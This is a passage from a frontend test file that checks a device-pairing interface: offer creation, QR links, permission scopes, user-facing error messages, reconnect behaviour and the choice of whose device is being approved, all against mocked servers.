    fireEvent.change(address, { target: { value: 'http://192.168.1.9:3141' } });
    await waitFor(() => expect(request.hasAttribute('disabled')).toBe(false));
    fireEvent.click(
      screen.getByRole('checkbox', {
        name: 'Allow an unencrypted connection',
      }),
    );
    expect(request.hasAttribute('disabled')).toBe(true);

    fireEvent.change(address, {
      target: { value: 'https://station.foo.ts.net' },
    });
    await waitFor(() => expect(screen.queryByText(hint)).toBeNull());
  });

  test('same-origin device flow asks the server for an HttpOnly browser session', async () => {
    const fetchMock = mockRequesterFetch()
      .mockResolvedValueOnce(
        response({
          requestId: 'request-cookie',
          offerId: 'offer-cookie',
          deviceName: 'This browser',
          scope: 'station:interactive',
          createdAt: Date.now(),
          status: 'pending',
        }),
      )
      .mockResolvedValueOnce(
        response({
          environmentId: 'environment-cookie',
          device: {
            id: 'device-cookie',
            name: 'This browser',
            scope: 'station:interactive',
            createdAt: Date.now(),
            revokedAt: null,
          },
          delivery: 'browser-cookie',
        }),
      );
    const onPaired = vi.fn();
    installCamera();
    render(<JoinDevicePairingPanel onPaired={onPaired} onCancel={vi.fn()} />);

    fireEvent.click(
      screen.getByRole('button', { name: 'Enter a pairing code' }),
    );
    fireEvent.change(screen.getByLabelText('Station server address'), {
      target: { value: window.location.origin },
    });
    fireEvent.change(screen.getByLabelText('Pairing code'), {
      target: { value: 'PAIRME2345' },
    });
    await connectWhenReady();

    await waitFor(() => expect(onPaired).toHaveBeenCalledOnce(), {
      timeout: 2_000,
    });
    expect(onPaired).toHaveBeenCalledWith(
      expect.objectContaining({
        browserSession: true,
        credential: undefined,
        endpoint: window.location.origin,
      }),
    );
    const exchange = fetchMock.mock.calls[1];
    expect(JSON.parse(String(exchange?.[1]?.body))).toMatchObject({
      delivery: 'browser-cookie',
    });
    expect(exchange?.[1]).toMatchObject({ credentials: 'same-origin' });
  });

  test('host creates a short-lived offer with manual fallback and no credential input', async () => {
    const offer = {
      protocolVersion: 1 as const,
      environmentId: 'environment-1',
      offerId: 'offer-1',
      challenge: 'challenge-1',
      manualCode: 'PAIRME2345',
      endpoint: 'https://station.example.test',
      scope: 'station:interactive',
      expiresAt: Date.now() + 60_000,
    };
    const fetchSpy = vi
      .spyOn(globalThis, 'fetch')
      .mockImplementation(async (input, init) => {
        const path = new URL(String(input)).pathname;
        if (path === '/api/pairing/requests') return response({ requests: [] });
        if (path === '/api/pairing/devices') return response({ devices: [] });
        if (path === '/api/pairing/offers' && init?.method === 'POST') {
          return response(offer, 201);
        }
        return response({ error: 'unexpected' }, 500);
      });

    render(
      <HostDevicePairingPanel
        apiBase="https://station.example.test"
        publicEndpoint="https://station.public.test"
        getCredential={() => 'operator-credential'}
        onCancel={vi.fn()}
      />,
    );
    expect(
      (screen.getByLabelText('Pairing endpoint') as HTMLInputElement).value,
    ).toBe('https://station.public.test');
    fireEvent.click(
      screen.getByRole('button', { name: 'Create pairing code' }),
    );

    expect(await screen.findByText('PAIRME2345')).toBeTruthy();
    await waitFor(() =>
      expect(
        screen.getByTestId('pairing-qr').getAttribute('data-payload'),
      ).toMatch(/^station-stable:\/\/pair\?/),
    );
    fireEvent.change(screen.getByLabelText('Pairing QR destination'), {
      target: { value: 'scanner' },
    });
    await waitFor(() =>
      expect(
        screen.getByTestId('pairing-qr').getAttribute('data-payload'),
      ).toBe(encodeDevicePairingPayload(offer)),
    );
    fireEvent.change(screen.getByLabelText('Pairing QR destination'), {
      target: { value: 'app' },
    });

    expect(screen.queryByLabelText(/credential/i)).toBeNull();
    const offerCall = fetchSpy.mock.calls.find(
      ([input]) => new URL(String(input)).pathname === '/api/pairing/offers',
    );
    expect(JSON.parse(String(offerCall?.[1]?.body))).toEqual({
      endpoint: 'https://station.public.test',
      // Standard is the default preset (station#1098 R3).
      scope: pairingScopePresetString('standard'),
      approval: 'on-request',
    });
    expect(
      (screen.getByLabelText('Pairing client channel') as HTMLSelectElement)
        .value,
    ).toBe('stable');
    fireEvent.change(screen.getByLabelText('Pairing client channel'), {
      target: { value: 'nightly' },
    });
    expect(
      (screen.getByLabelText('Pairing QR destination') as HTMLSelectElement)
        .value,
    ).toBe('app');
    expect(
      (screen.getByLabelText('Pairing client channel') as HTMLSelectElement)
        .value,
    ).toBe('nightly');
    await waitFor(() =>
      expect(
        screen.getByTestId('pairing-qr').getAttribute('data-payload'),
      ).toMatch(/^station-nightly:\/\/pair\?/),
    );
    expect(
      screen.queryByRole('link', { name: /App Store|Google Play|nightly/ }),
    ).toBeNull();
    const writeText = vi.fn().mockResolvedValue(undefined);
    Object.assign(navigator, { clipboard: { writeText } });
    fireEvent.click(screen.getByRole('button', { name: 'Copy pairing link' }));
    await waitFor(() =>
      expect(writeText).toHaveBeenCalledWith(
        expect.stringMatching(
          /^station-nightly:\/\/pair\?linkVersion=1&clientChannel=nightly&payload=/,
        ),
      ),
    );
    fireEvent.change(screen.getByLabelText('Browser app address'), {
      target: { value: 'https://web.station.test' },
    });
    fireEvent.click(screen.getByRole('button', { name: 'Copy browser link' }));
    await waitFor(() =>
      expect(writeText).toHaveBeenLastCalledWith(
        expect.stringMatching(/^https:\/\/web.station.test\/#station-pairing=/),
      ),
    );
    expect(globalThis.fetch).toHaveBeenCalledWith(
      new URL('https://station.example.test/api/pairing/offers'),
      expect.objectContaining({
        headers: expect.objectContaining({
          Authorization: 'Bearer operator-credential',
        }),
      }),
    );
  });

  test.each([
    ['Read-only', 'orchestration:read'],
    [
      'Full device access',
      'orchestration:read orchestration:operate terminal:operate coding:exec approval:full-access',
    ],
  ])(
    'selecting %s sends exactly its assigned invitation scope',
    async (label, scope) => {
      const offer = {
        protocolVersion: 1,
        environmentId: 'environment-1',
        offerId: 'offer-1',
        challenge: 'challenge-1',
        manualCode: 'PAIRME2345',
        endpoint: 'https://station.example.test',
        scope,
        expiresAt: Date.now() + 60_000,
      };
      const fetchSpy = vi
        .spyOn(globalThis, 'fetch')
        .mockImplementation(async (input, init) => {
          const path = new URL(String(input)).pathname;
          if (path === '/api/pairing/requests')
            return response({ requests: [] });
          if (path === '/api/pairing/devices') return response({ devices: [] });
          if (path === '/api/pairing/offers' && init?.method === 'POST') {
            return response(offer, 201);
          }
          return response({ error: 'unexpected' }, 500);
        });

      render(
        <HostDevicePairingPanel
          apiBase="https://station.example.test"
          publicEndpoint="https://station.public.test"
          getCredential={() => 'operator-credential'}
          onCancel={vi.fn()}
        />,
      );

      fireEvent.click(screen.getByRole('radio', { name: new RegExp(label) }));
      fireEvent.click(
        screen.getByRole('button', { name: 'Create pairing code' }),
      );

      expect(await screen.findByText('PAIRME2345')).toBeTruthy();
      const offerCall = fetchSpy.mock.calls.find(
        ([input]) => new URL(String(input)).pathname === '/api/pairing/offers',
      );
      expect(JSON.parse(String(offerCall?.[1]?.body))).toEqual({
        endpoint: 'https://station.public.test',
        scope,
        approval: 'on-request',
      });
    },
  );

  test.each([
    [
      401,
      { error: { code: 'authentication_required' } },
      {},
      "This device's access to this Station needs review. Reconnect it, then try again.",
    ],
    [
      403,
      { error: { code: 'insufficient_scope' } },
      {},
      'This device cannot create pairing codes.',
    ],
    [
      403,
      { error: 'owner_login_unconfirmed' },
      {},
      'Station doesn’t know yet whether this device is yours. Answer that under Needs you on Station’s computer, then try again.',
    ],
    [
      403,
      { error: { code: 'policy_denied' } },
      {},
      'This Station refused to create a pairing code. Ask its operator to review this device’s access.',
    ],
    [
      403,
      { error: { code: 'origin_forbidden' } },
      {},
      'This page’s address isn’t on this Station’s allowed addresses. Add it in Manage Station › Devices with access › Allowed addresses, then try again.',
    ],
    [
      429,
      { error: { code: 'rate_limited' } },
      { 'Retry-After': '37' },
      'Too many pairing attempts. Try again in 37 seconds.',
    ],
    [
      429,
      { error: { code: 'rate_limited' } },
      { 'Retry-After': '999999999999' },
      'Too many pairing attempts. Wait a moment, then try again.',
    ],
    [
      400,
      { error: 'invalid_request' },
      {},
      'Use a valid HTTPS address that the other device can reach.',
    ],
    [
      422,
      { error: 'validation_failed' },
      {},
      'Use a valid HTTPS address that the other device can reach.',
    ],
  ])(
    'explains pairing offer failure %s without exposing server internals',
    async (status, body, headers, expected) => {
      vi.spyOn(globalThis, 'fetch').mockImplementation(async (input, init) => {
        const path = new URL(String(input)).pathname;
        if (path === '/api/pairing/requests') {
          return response({ requests: [] });
        }
        if (path === '/api/pairing/devices') {
          return response({ devices: [] });
        }
        if (path === '/api/pairing/offers' && init?.method === 'POST') {
          return new Response(JSON.stringify(body), {
            status,
            headers: { 'Content-Type': 'application/json', ...headers },
          });
        }
        return response({ error: 'unexpected' }, 500);
      });

      render(
        <HostDevicePairingPanel
          apiBase="https://station.example.test"
          publicEndpoint="https://station.public.test"
          getCredential={() => 'operator-credential'}
          onCancel={vi.fn()}
        />,
      );
      fireEvent.click(
        screen.getByRole('button', { name: 'Create pairing code' }),
      );

      expect(
        (await screen.findByRole('alert')).querySelector('p')?.textContent,
      ).toBe(expected);
      if (
        'error' in body &&
        typeof body.error === 'object' &&
        body.error.code === 'insufficient_scope'
      ) {
        expect(
          screen.getByRole('region', {
            name: 'Create an invitation on your computer',
          }),
        ).toBeTruthy();
      }
      expect(screen.queryByTestId('pairing-qr')).toBeNull();
      expect(
        screen.getByRole('button', { name: 'Create pairing code' }),
      ).toBeTruthy();
    },
  );

  test.each([
    [
      'a rejected request',
      () => Promise.reject(new TypeError('network unavailable')),
    ],
    [
      'a malformed success response',
      () =>
        Promise.resolve(
          new Response('{not-json', {
            status: 201,
            headers: { 'Content-Type': 'application/json' },
          }),
        ),
    ],
  ])(
    'handles %s without exposing transport details',
    async (_label, createResponse) => {
      vi.spyOn(globalThis, 'fetch').mockImplementation(async (input, init) => {
        const path = new URL(String(input)).pathname;
        if (path === '/api/pairing/requests') {
          return response({ requests: [] });
        }
        if (path === '/api/pairing/devices') {
          return response({ devices: [] });
        }
        if (path === '/api/pairing/offers' && init?.method === 'POST') {
          return createResponse();
        }
        return response({ error: 'unexpected' }, 500);
      });

      render(
        <HostDevicePairingPanel
          apiBase="https://station.example.test"
          publicEndpoint="https://station.public.test"
          getCredential={() => 'operator-credential'}
          onCancel={vi.fn()}
        />,
      );
      fireEvent.click(
        screen.getByRole('button', { name: 'Create pairing code' }),
      );

      expect((await screen.findByRole('alert')).textContent).toBe(
        'Could not create a pairing code. Check the connection and try again.',
      );
      expect(document.body.textContent).not.toContain('network unavailable');
      expect(document.body.textContent).not.toContain('not-json');
    },
  );

  test('an auth-rejected offer creation renders the styled alert and its Reconnect control clears it (#2228)', async () => {
    const onReconnect = vi.fn().mockResolvedValue(true);
    vi.spyOn(globalThis, 'fetch').mockImplementation(async (input, init) => {
      const path = new URL(String(input)).pathname;
      if (path === '/api/pairing/requests') return response({ requests: [] });
      if (path === '/api/pairing/devices') return response({ devices: [] });
      if (path === '/api/pairing/offers' && init?.method === 'POST') {
        // The auth boundary's own shape, not a flat string: this is what the
        // desktop actually receives when its stored grant is dead.
        return response({ error: { code: 'authentication_required' } }, 401);
      }
      return response({ error: 'unexpected' }, 500);
    });

    render(
      <HostDevicePairingPanel
        apiBase="https://station.example.test"
        publicEndpoint="https://station.public.test"
        getCredential={() => 'operator-credential'}
        onCancel={vi.fn()}
        onReconnect={onReconnect}
      />,
    );
    fireEvent.click(
      screen.getByRole('button', { name: 'Create pairing code' }),
    );

    const alert = await screen.findByRole('alert');
    // The refusal must be distinguishable from body copy: it carries the
    // destructive alert styling, not a bare unstyled div.
    expect(alert.className).toBe('pairing-error');
    expect(alert.textContent).toContain(
      "This device's access to this Station needs review",
    );
    fireEvent.click(
      screen.getByRole('button', { name: 'Reconnect this Station' }),
    );
    await waitFor(() => expect(onReconnect).toHaveBeenCalledOnce());
    // A successful reconnect clears the refusal; the operator can retry
    // offer creation against the re-authorized connection.
    await waitFor(() => expect(screen.queryByRole('alert')).toBeNull());
  });

  test('a failed reconnect stays paused through polling and rerender until explicit retry (#2228)', async () => {
    vi.useFakeTimers();
    try {
      const retry = deferred<boolean>();
      const onReconnect = vi
        .fn()
        .mockResolvedValueOnce(false)
        .mockReturnValueOnce(retry.promise);
      const request = vi.fn(
        async (input: RequestInfo | URL, _init?: RequestInit) => {
          const path = new URL(String(input)).pathname;
          if (path === '/api/pairing/requests')
            return response({ requests: [] });
          if (path === '/api/pairing/devices') return response({ devices: [] });
          if (path === '/api/pairing/endpoint-check')
            return response({
              endpoint: 'https://station.public.test',
              result: 'same-station',
            });
          if (path === '/api/pairing/offers')
            return response(
              { error: { code: 'authentication_required' } },
              401,
            );
          throw new Error('Unexpected pairing request');
        },
      );
      const panel = (credential = 'retired-fixture') => (
        <HostDevicePairingPanel
          apiBase="https://station.example.test"
          publicEndpoint="https://station.public.test"
          getCredential={() => credential}
          onCancel={vi.fn()}
          onReconnect={onReconnect}
          request={request}
        />
      );
      const view = render(panel());
      await act(async () => undefined);
      await act(async () => {
        fireEvent.click(
          screen.getByRole('button', { name: 'Create pairing code' }),
        );
      });
      const reconnect = () =>
        screen.getByRole('button', { name: 'Reconnect this Station' });
      const before = request.mock.calls.length;
      expect(
        request.mock.calls.map(([url]) => new URL(String(url)).pathname),
      ).toEqual([
        '/api/pairing/requests',
        '/api/pairing/devices',
        '/api/pairing/endpoint-check',
        '/api/pairing/offers',
      ]);
      await act(async () => {
        fireEvent.click(reconnect());
      });
      expect(screen.getByRole('alert').textContent).toMatch(/reopen Station/);
      view.rerender(panel());
      await act(async () => vi.advanceTimersByTimeAsync(3000));
      expect(request).toHaveBeenCalledTimes(before);
      expect(onReconnect).toHaveBeenCalledOnce();
      fireEvent.click(reconnect());
      expect(
        screen
          .getByRole('button', { name: 'Reconnecting…' })
          .hasAttribute('disabled'),
      ).toBe(true);
      view.rerender(panel('fresh-fixture'));
      await act(async () => vi.advanceTimersByTimeAsync(2000));
      expect(request).toHaveBeenCalledTimes(before);
      await act(async () => retry.resolve(true));
      expect(onReconnect).toHaveBeenCalledTimes(2);
      expect(
        request.mock.calls
          .slice(before)
          .map(([input, init]) => [
            new URL(String(input)).pathname,
            new Headers(init?.headers).get('Authorization'),
          ]),
      ).toEqual([
        ['/api/pairing/requests', 'Bearer fresh-fixture'],
        ['/api/pairing/devices', 'Bearer fresh-fixture'],
      ]);
      expect(screen.queryByRole('alert')).toBeNull();
    } finally {
      vi.useRealTimers();
    }
  });

  test('the Reconnect control appears only for the auth class of an offered reconnect (#2228)', async () => {
    // An auth rejection WITHOUT a reconnect affordance: copy only.
    vi.spyOn(globalThis, 'fetch').mockImplementation(async (input, init) => {
      const path = new URL(String(input)).pathname;
      if (path === '/api/pairing/requests') return response({ requests: [] });
      if (path === '/api/pairing/devices') return response({ devices: [] });
      if (path === '/api/pairing/offers' && init?.method === 'POST') {
        return response({ error: { code: 'authentication_required' } }, 401);
      }
      return response({ error: 'unexpected' }, 500);
    });

    const first = render(
      <HostDevicePairingPanel
        apiBase="https://station.example.test"
        publicEndpoint="https://station.public.test"
        getCredential={() => 'operator-credential'}
        onCancel={vi.fn()}
      />,
    );
    fireEvent.click(
      screen.getByRole('button', { name: 'Create pairing code' }),
    );
    await screen.findByRole('alert');
    expect(
      screen.queryByRole('button', { name: 'Reconnect this Station' }),
    ).toBeNull();
    first.unmount();

    // A non-auth refusal (rate limited) never offers Reconnect, even when
    // the host supplies the affordance.
    vi.spyOn(globalThis, 'fetch').mockImplementation(async (input, init) => {
      const path = new URL(String(input)).pathname;
      if (path === '/api/pairing/requests') return response({ requests: [] });
      if (path === '/api/pairing/devices') return response({ devices: [] });
      if (path === '/api/pairing/offers' && init?.method === 'POST') {
        return response({ error: 'rate_limited' }, 429);
      }
      return response({ error: 'unexpected' }, 500);
    });
    render(
      <HostDevicePairingPanel
        apiBase="https://station.example.test"
        publicEndpoint="https://station.public.test"
        getCredential={() => 'operator-credential'}
        onCancel={vi.fn()}
        onReconnect={vi.fn().mockResolvedValue(true)}
      />,
    );
    fireEvent.click(
      screen.getByRole('button', { name: 'Create pairing code' }),
    );
    expect(await screen.findByRole('alert')).toBeTruthy();
    expect(
      screen.queryByRole('button', { name: 'Reconnect this Station' }),
    ).toBeNull();
  });

  test('seeds the endpoint field from a remembered reachable address (#2228 slice 3)', () => {
    const suggestionKey =
      'station-pairing-endpoint-suggestion:v1:https://station.example.test';
    globalThis.localStorage.setItem(
      suggestionKey,
      'https://station.example.ts.net:3773',
    );
    try {
      render(
        <HostDevicePairingPanel
          apiBase="https://station.example.test"
          publicEndpoint="http://127.0.0.1:38141"
          getCredential={() => 'operator-credential'}
          onCancel={vi.fn()}
        />,
      );
      // The remembered tailnet address outranks the active connection's
      // loopback URL as the field's starting value.
      expect(
        (screen.getByLabelText('Pairing endpoint') as HTMLInputElement).value,
      ).toBe('https://station.example.ts.net:3773');
    } finally {
      globalThis.localStorage.removeItem(suggestionKey);
    }
  });

  test('remembering a reachable offer address replaces a loopback default and clears the warning (#2228 slice 3)', async () => {
    const suggestionKey =
      'station-pairing-endpoint-suggestion:v1:https://station.example.test';
    globalThis.localStorage.removeItem(suggestionKey);
    try {
      const offer = {
        protocolVersion: 1 as const,
        environmentId: 'environment-1',
        offerId: 'offer-1',
        challenge: 'challenge-1',
        manualCode: 'PAIRME2345',
        endpoint: 'https://station.example.test',
        scope: 'station:interactive',
        expiresAt: Date.now() + 60_000,
      };
      vi.spyOn(globalThis, 'fetch').mockImplementation(async (input, init) => {
        const path = new URL(String(input)).pathname;
        if (path === '/api/pairing/requests') return response({ requests: [] });
        if (path === '/api/pairing/devices') return response({ devices: [] });
        if (path === '/api/pairing/offers' && init?.method === 'POST') {
          return response(offer, 201);
        }
        return response({ error: 'unexpected' }, 500);
      });

      render(
        <HostDevicePairingPanel
          apiBase="https://station.example.test"
          publicEndpoint="http://127.0.0.1:38141"
          getCredential={() => 'operator-credential'}
          onCancel={vi.fn()}
        />,
      );

      // The loopback default is named at the field, before it ever reaches a
      // QR code: error-styled border and the phone-reach warning, not the
      // neutral hint.
      expect(screen.getByRole('note').textContent).toContain(
        'Localhost points to the phone.',
      );
      fireEvent.change(screen.getByLabelText('Pairing endpoint'), {
        target: { value: 'https://station.example.ts.net:3773' },
      });
      await waitFor(() => expect(screen.queryByRole('note')).toBeNull());

      fireEvent.click(
        screen.getByRole('button', { name: 'Create pairing code' }),
      );
      expect(await screen.findByText('PAIRME2345')).toBeTruthy();
      // The reachable address the operator typed is remembered for next time.
      expect(globalThis.localStorage.getItem(suggestionKey)).toBe(
        'https://station.example.ts.net:3773',
      );
    } finally {
      globalThis.localStorage.removeItem(suggestionKey);
    }
  });
});

test('pending approval counts down from its saved expiry without announcing every tick', async () => {
  vi.useFakeTimers({
    toFake: [
      'Date',
      'setTimeout',
      'clearTimeout',
      'setInterval',
      'clearInterval',
    ],
  });
  vi.setSystemTime(new Date('2026-09-08T20:00:00Z'));
  vi.spyOn(globalThis, 'fetch').mockImplementation(() => new Promise(() => {}));
  savePendingExchange({
    matchNumber: MATCH_NUMBER,
    endpoint: window.location.origin,
    offerId: 'timer-offer',
    proof: 'timer-proof',
    requestId: 'timer-request',
    expiresAt: Date.now() + 300_000,
    expectedEnvironmentId: 'timer-environment',
    browserSession: true,
    requestKind: 'direct',
  });
  const view = render(
    <JoinDevicePairingPanel
      initialMode="direct"
      onPaired={vi.fn()}
      onCancel={vi.fn()}
    />,
  );
  expect(
    screen.getByText('If you close this tab, you may need to pair again.'),
  ).toBeTruthy();
  expect(screen.getByText('Expires in 5m 00s').getAttribute('aria-live')).toBe(
    'off',
  );
  await act(async () => {
    await vi.advanceTimersByTimeAsync(1000);
  });
  expect(screen.getByText('Expires in 4m 59s')).toBeTruthy();
  view.unmount();
  vi.useRealTimers();
});

describe('explicit verified-person pairing consent', () => {
  test('immutable guest intent offers only explicit account-bound approval', async () => {
    const request = {
      requestId: 'guest-account-request',
      offerId: 'guest-account-offer',
      deviceName: 'Guest browser',
      status: 'pending',
      source: 'same-origin',
      requireAccountBinding: true,
      accountCandidate: {
        issuer: 'https://accounts.example.test',
        subject: 'guest-123',
        displayName: 'Guest Account',
      },
      expiresAt: Date.now() + 60_000,
    };
    vi.spyOn(globalThis, 'fetch').mockImplementation(async (input) => {
      const path = new URL(String(input)).pathname;
      if (path === '/api/pairing/requests')
        return response({ requests: [request] });
      if (path === '/api/pairing/devices') return response({ devices: [] });
      return response({ error: 'unexpected' }, 500);
    });
    render(
      <HostDevicePairingPanel
        apiBase="https://station.example.test"
        publicEndpoint="https://station.example.test"
        getCredential={() => 'operator-credential'}
        onCancel={vi.fn()}
      />,
    );
    const group = await screen.findByRole('group', {
      name: 'Whose device is this?',
    });
    expect(within(group).getAllByRole('radio')).toHaveLength(1);
    const guest = within(group).getByRole('radio', {
      name: 'Guest Account’s device They use Station as themselves, in the Projects they’re added to. At first they can only read shared work. Station may ask for your passkey.',
    });
    expect((guest as HTMLInputElement).checked).toBe(false);
    expect(
      (screen.getByRole('button', { name: 'Approve' }) as HTMLButtonElement)
        .disabled,
    ).toBe(true);
  });

  test.each([
    [false, false],
    [true, true],
    [true, false],
  ])(
    'person binding is sent only after its checkbox is selected (%s)',
    async (bindPerson, acknowledged) => {
      const request = {
        requestId: 'person-request',
        offerId: 'person-offer',
        deviceName: 'Collaborator phone',
        status: 'pending',
        source: 'tailnet',
        requester: {
          provider: 'tailscale-serve',
          login: 'collaborator@example.test',
        },
        expiresAt: Date.now() + 60_000,
      };
      let approved = false;
      const fetchSpy = vi
        .spyOn(globalThis, 'fetch')
        .mockImplementation(async (input) => {
          const path = new URL(String(input)).pathname;
          if (path === '/api/pairing/requests')
            return response({ requests: approved ? [] : [request] });
          if (path === '/api/pairing/devices') return response({ devices: [] });
          if (path === '/api/pairing/requests/person-request/confirm') {
            approved = true;
            return response({
              ...request,
              status: 'confirmed',
              ...(acknowledged ? { personBindingApproved: true } : {}),
            });
          }
          return response({ error: 'unexpected' }, 500);
        });
      render(
        <HostDevicePairingPanel
          apiBase="https://station.example.test"
          publicEndpoint="https://station.example.test"
          getCredential={() => 'operator-credential'}
          onCancel={vi.fn()}
        />,
      );
      const consent = await screen.findByRole('checkbox', {
        name: /Recognize this device as collaborator@example.test/,
      });
      expect((consent as HTMLInputElement).checked).toBe(false);
      if (bindPerson) fireEvent.click(consent);
      enterMatchNumber();
      fireEvent.click(screen.getByRole('button', { name: 'Approve' }));
      await waitFor(() => expect(approved).toBe(true));
      if (bindPerson && !acknowledged)
        expect(
          await screen.findByText(
            /did not confirm person binding.*Devices with access/,
          ),
        ).toBeTruthy();
      const call = fetchSpy.mock.calls.find(([input]) =>
        new URL(String(input)).pathname.endsWith('/person-request/confirm'),
      );
      expect(call).toBeDefined();
      expect(call![1]?.method).toBe('POST');
      expect(call![1]?.body).toBe(
        JSON.stringify({
          ...(bindPerson ? { bindVerifiedIdentity: true } : {}),
          matchNumber: MATCH_NUMBER,
        }),
      );
    },
  );

  /**
   * RD-2: every device belongs to a principal. For a Tailscale login that
   * isn't on record as the operator's Station asks "Whose device is this?",
   * and nothing is preselected. A viewer who is not the operator binds the
   * requester without being asked, and cannot approve a request with no
   * verified identity. The operator's own login shows no choice at all.
   */
  describe('whose device an approval makes it', () => {
    const tailnetRequest = (deviceOwner?: string) => ({
      requestId: 'owner-request',
      offerId: 'owner-offer',
      deviceName: 'Someone phone',
      status: 'pending',
      source: 'tailnet',
      requester: { provider: 'tailscale-serve', login: 'someone@example.test' },
      expiresAt: Date.now() + 60_000,
      ...(deviceOwner ? { deviceOwner } : {}),
    });
    const renderWith = (
      list: { status: number; body: { requests: Record<string, unknown>[] } },
      confirmation?: { status: number; body: object },
      loginAnswers: LoginOwnerAnswer[] = [],
    ) => {
      let approved = false;
      const fetchSpy = vi
        .spyOn(globalThis, 'fetch')
        .mockImplementation(async (input) => {
          const path = new URL(String(input)).pathname;
          if (path === '/api/pairing/requests')
            return response(
              approved ? { requests: [] } : list.body,
              list.status,
            );
          if (path === '/api/pairing/devices')
            return response({ devices: [], loginAnswers });
          if (
            path === '/api/pairing/requests/owner-request/confirm' &&
            confirmation
          ) {
            approved = true;
            return response(confirmation.body, confirmation.status);
          }
          return response({ error: 'unexpected' }, 500);
        });
      render(
        <HostDevicePairingPanel
          apiBase="https://station.example.test"
          publicEndpoint="https://station.example.test"
          getCredential={() => 'operator-credential'}
          onCancel={vi.fn()}
        />,
      );
      const confirmBody = async () => {
        await waitFor(() => {
          expect(approved).toBe(true);
          expect(screen.queryByRole('button', { name: 'Approve' })).toBeNull();
        });
        expect(screen.queryByText(/did not confirm person binding/)).toBeNull();
        return fetchSpy.mock.calls.find(([input]) =>
          new URL(String(input)).pathname.endsWith('/owner-request/confirm'),
        )?.[1]?.body;
      };
      return { confirmBody };
    };

    const preview = (request: Record<string, unknown>) =>
      renderWith({ status: 200, body: { requests: [request] } });
    const ownerNotice =
      'This device will be yours. It acts as you, the Station owner, with the access you approve here.';

    test('explains owner access for a device without a verified login', async () => {
      preview({
        ...tailnetRequest('operator'),
        source: 'same-origin',
        requester: undefined,
      });
      await screen.findByRole('button', { name: 'Approve' });
      expect(screen.getByText(ownerNotice)).toBeTruthy();
      expect(
        screen.queryByRole('group', { name: 'Whose device is this?' }),
      ).toBeNull();
    });

    test.each([
      ['This is my device', { bindVerifiedIdentity: false }],
      ['Somebody else’s device', { bindVerifiedIdentity: true }],
    ] as const)(
      'for a login that isn’t theirs the operator chooses “%s” before approving',
      async (choice, binding) => {
        const login = `app-${binding.bindVerifiedIdentity}@example.test`;
        const replies = pairingReplies(login, 'Phone · Safari', 'ask', 'app');
        const { confirmBody } = renderWith(
          replies.list,
          replies.confirmed(binding.bindVerifiedIdentity),
        );
        const group = await screen.findByRole('group', {
          name: 'Whose device is this?',
        });
        expect(screen.getByText(`Asking as ${login}`)).toBeTruthy();
        expect(screen.queryByText(ownerNotice)).toBeNull();
        const warning = `Choose “This is my device” only if ${login} is your own. Everything under it will act as you, the Station owner, and can run commands on Station’s computer.`;
        expect(within(group).queryByText(warning)).toBeNull();
        expect(
          within(group).getByText('Choose whose device this is first.'),
        ).toBeTruthy();

        expect(
          within(group).getByText(/applies to everything under this sign-in/),
        ).toBeTruthy();
        for (const option of within(group).getAllByRole('radio'))
          expect((option as HTMLInputElement).checked).toBe(false);
        expect(
          screen.queryByRole('checkbox', { name: /Recognize this device/ }),
        ).toBeNull();
        enterMatchNumber();
        const approve = screen.getByRole('button', {
          name: 'Approve',
        }) as HTMLButtonElement;
        expect(approve.disabled).toBe(true);
        fireEvent.click(
          within(group).getByRole('radio', { name: new RegExp(choice) }),
        );
        expect(approve.disabled).toBe(false);
        expect(Boolean(within(group).queryByText(warning))).toBe(
          !binding.bindVerifiedIdentity,
        );
        expect(
          within(group).queryByText('Choose whose device this is first.'),
        ).toBeNull();
        fireEvent.click(approve);
        expect(await confirmBody()).toBe(
          JSON.stringify({ ...binding, matchNumber: MATCH_NUMBER }),
        );
      },
    );

    test.each([true, false])(
      'explains account sign-out with a Tailscale login recorded as the owner’s: %s',
      async (mine) => {
        const request = {
          ...tailnetRequest(),
          accountCandidate: {
            issuer: 'https://accounts.example.test',
            subject: 'account-123',
            displayName: 'Sam',
          },
        };
        renderWith({ status: 200, body: { requests: [request] } }, undefined, [
          {
            login: request.requester.login,
            decision: mine ? 'mine' : 'open',
            ownLogin: false,
            preparedDeviceIds: [],
          },
        ]);
        const group = within(
          await screen.findByRole('group', { name: 'Whose device is this?' }),
        );
        expect(screen.queryByText(ownerNotice)).toBeNull();
        // A login recorded as the owner's is not offered as somebody else's.
        expect(
          group.queryByRole('radio', {
            name: 'someone@example.test’s device They use Station as themselves, in the Projects they’re added to.',
          }),
        ).toEqual(
          mine
            ? null
            : group.getByRole('radio', {
                name: 'someone@example.test’s device They use Station as themselves, in the Projects they’re added to.',
              }),
        );
        const owner =
          "This is my device Once Sam signs out there, it acts as you, the Station owner, with the access you approve here. That can include running commands on Station's computer.";
        expect(
          group.getByRole('radio', {
            name: mine
              ? owner
              : `${owner} Station may also ask you whose someone@example.test is.`,
          }),
        ).toBeTruthy();
      },
    );

    test('warns about the computer’s sign-in only when giving that device to somebody else', async () => {
      preview({ ...tailnetRequest('ask'), ownerHostLogin: true });
      const card = within(
        await screen.findByRole('group', { name: 'Whose device is this?' }),
      );
      const warning = /is the sign-in of Station’s computer/;
      expect(card.queryByText(warning)).toBeNull();
      fireEvent.click(
        card.getByRole('radio', { name: /Somebody else’s device/ }),
      );
      expect(card.getByText(warning)).toBeTruthy();
      fireEvent.click(card.getByRole('radio', { name: 'This is my device' }));
      expect(card.queryByText(warning)).toBeNull();
    });

    test.each([
      ['operator-required', undefined],
      ['ask', 'passkey-page'],
      ['person', 'passkey-page'],
    ] as const)(
      'points to an owner surface for %s with %s',
      async (deviceOwner, numberEntry) => {
        if (deviceOwner === 'operator-required')
          renderWith(
            pairingReplies(
              'mine@example.test',
              'Phone · Safari',
              'operator-required',
              'passkey',
            ).list,
          );
        else preview({ ...tailnetRequest(deviceOwner), numberEntry });
        expect(
          await screen.findByText(
            /Only the Station owner can answer this: on Station’s computer, or on a phone of theirs with full access/,
          ),
        ).toBeTruthy();
        expect(
          screen.queryAllByRole('radio', {
            name: /This is my device|Somebody else’s device/,
          }),
        ).toHaveLength(0);
        expect(screen.queryByText(/Next, type the number/)).toBeNull();
        expect(
          screen.queryByRole('textbox', { name: /Number shown/ }),
        ).toBeNull();
        expect(
          screen.getByRole<HTMLButtonElement>('button', {
            name: /^(Approve|Continue)$/,
          }).disabled,
        ).toBe(true);
      },
    );

    test('a browser with both identities can use its verified login or ordinary device access', async () => {
      preview({
        ...tailnetRequest(),
        accountCandidate: {
          issuer: 'https://accounts.example.test',
          subject: 'account-123',
          displayName: 'Collaborator Account',
        },
      });
      const person = await screen.findByRole('radio', {
